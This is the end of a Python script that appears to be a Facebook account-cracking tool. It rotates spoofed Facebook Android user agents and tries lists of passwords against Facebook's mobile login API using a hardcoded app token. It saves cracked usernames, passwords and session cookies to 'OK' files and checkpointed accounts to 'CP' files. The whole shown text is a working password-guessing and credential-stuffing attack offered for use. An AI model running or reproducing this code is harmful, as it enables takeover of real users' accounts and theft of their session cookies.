	ua3 = '[FBAN/FB4A;FBAV/' + str(random.randint(10, 100)) + '.0.0.' + str(random.randint(4000, 5000)) + ';FBBV/' + str(random.randint(4000000, 5000000)) + ';[FBAN/FB4A;FBAV/331.0.0.1.192;FBBV/750297016;FBDM/' + '{density=3.375,width=720,height=2265}' + ';FBLC/vi_VN;FBRV/210430229;FBCR/Telenor SE;FBMF/samsung;FBBD/Galaxy A Quantum;FBPN/com.facebook.katana;FBDV/SM-J210F;FBSV/7.0.0;FBOP/19;FBCA/arm64-v8a:;]'
	ua4 = '[FBAN/Orca-Android;FBAV/' + str(random.randint(11, 99)) + '.0.0.' + str(random.randint(1111, 9999)) + ';FBBV/' + str(random.randint(1111111, 9999999)) + ';[FBAN/FB4A;FBAV/294.0.0.7.179;FBBV/743739304;FBDM/' + '{density=2.3,width=1080,height=1406}' + ';FBLC/es_ES;FBRV/767841939;FBCR/MtelBG;FBMF/Xiaomi;FBBD/Redmi;FBPN/com.facebook.katana;FBDV/M2101K9G;FBSV/9;FBOP/1;FBCA/arm64-v8a:;]'
	ua5 = '[FBAN/Orca-Android;FBAV/' + str(random.randint(11, 77)) + '.0.0.' + str(random.randrange(9, 49)) + str(random.randint(11, 318)) + ';FBBV/' + str(random.randint(11111111, 77777777)) + ';[FBAN/FB4A;FBAV/379.0.0.2.111;FBBV/278329258;FBDM/' + '{density=3.4,width=1080,height=1497}' + ';FBLC/id_ID;FBRV/736649101;FBCR/Ufone;FBMF/Xiaomi;FBBD/Redmi;FBPN/com.facebook.katana;FBDV/AT&amp;amp-T;FBSV/9;FBOP/1;FBCA/arm64-v8a:;]'
	ua6 = '[FBAN/Orca-Android;FBAV/' + str(random.randint(10, 100)) + '.0.0.' + str(random.randint(4000, 5000)) + ';FBBV/' + str(random.randint(4000000, 5000000)) + ';[FBAN/FB4A;FBAV/396.0.0.1.100;FBBV/913722709;FBDM/' + '{density=2.4,width=1080,height=1420}' + ';FBLC/ it_IT;FBRV/449123051;FBCR/MtelBG;FBMF/Xiaomi;FBBD/Xiaomi;FBPN/com.facebook.katana;FBDV/Redmi Note 8T;FBSV/10;FBOP/1;FBCA/arm64-v8a:;]'
	return random.choice([ua1, ua2, ua3, ua4, ua5, ua6])
                #━━━━━━━━━━━[ REGULAR DEF ]━━━━━━━━━━━#
def regular(idf,pwv):
	global loop,ok,cp
	prog.update(des,description=f'\r[bold white]{(loop)}/{len(id)}[/] [green]OK:[green]{(ok)}[/] [yellow]CP:[yellow]{(cp)}')
	prog.advance(des)
	pro = ____ua____()
	ses = requests.Session()
	for pw in pwv:
		try:
			link = ses.get('https://web.facebook.com/login/?privacy_mutation_token=eyJ0eXBlIjowLCJjcmVhdGlvbl90aW1lIjoxNzQyNDk4MjQwLCJjYWxsc2l0ZV9pZCI6MjY5NTQ4NDUzMDcyMDk1MX0%3D&locale=id_ID').text			
			data = {'adid': str(uuid.uuid4()),'format': 'json','device_id': str(uuid.uuid4()),'email': idf,'password': pw,'generate_analytics_claim': '1','family_device_id': str(uuid.uuid4()),'generate_session_cookies': '1','advertiser_id': str(uuid.uuid4()),'source': 'login','method': 'auth.login','locale': 'id_ID','client_country_code': 'ID','fb_api_req_friendly_name': 'authenticate','fb_api_caller_class': 'AuthOperations$PasswordAuthOperation','api_key': '256002347743983','access_token': '256002347743983|374e60f8b9bb6b8cbb30f78030438895',}
			head = {'host': 'b-graph.facebook.com','x-fb-connection-quality': 'EXCELLENT','x-fb-sim-hni': '51001','x-fb-net-hni': '51001','user-agent': pro,'content-type': 'application/x-www-form-urlencoded','x-fb-connection-type': 'MOBILE.LTE','accept-encoding': 'gzip, deflate',}
			response = ses.post("https://b-graph.facebook.com/auth/login",data=data, headers=head, allow_redirects=False,verify=True).json()
			if "session_key" in response:
				ok+=1
				coki = ";".join(i["name"]+"="+i["value"] for i in response["session_cookies"])
				tree = Tree(f"[bold green]Login Succesfull")
				tree.add(f'[bold white]Informasi Account')
				tree.add(f'[bold white]Username  : [bold green]{idf}')
				tree.add(f'[bold white]Password  : [bold green]{pw}')
				tree.add(f'[bold white]Cookies   : [bold green]{coki}')
				cetak(tree) 
				open('OK/'+'stor.txt','a').write(idf+'|'+pw+'|'+kuki+'|''\n')
				break			
			elif 'User must verify their account' in response['error']['message']:
				cp+=1
				tree = Tree(f"[bold white]Login Checkpoint")
				tree.add(f'[bold white]Informasi Account')
				tree.add(f'[bold white]Username  : [bold yellow]{idf}')
				tree.add(f'[bold white]Password  : [bold yellow]{pw}')
				tree.add(f'[bold white]Useragent : [bold red]{pro}')
				cetak(tree) 
				open('CP/'+'stor.txt','a').write(idf+'|'+pw+'|'+'\n')
				break			
			else:
				continue
		except requests.exceptions.ConnectionError:
			time.sleep(31)
	loop+=1

if __name__=='__main__':
	try:os.system('git pull')
	except:pass
	try:os.mkdir('OK')
	except:pass
	try:os.mkdir('CP')
	except:pass
	Main()
	

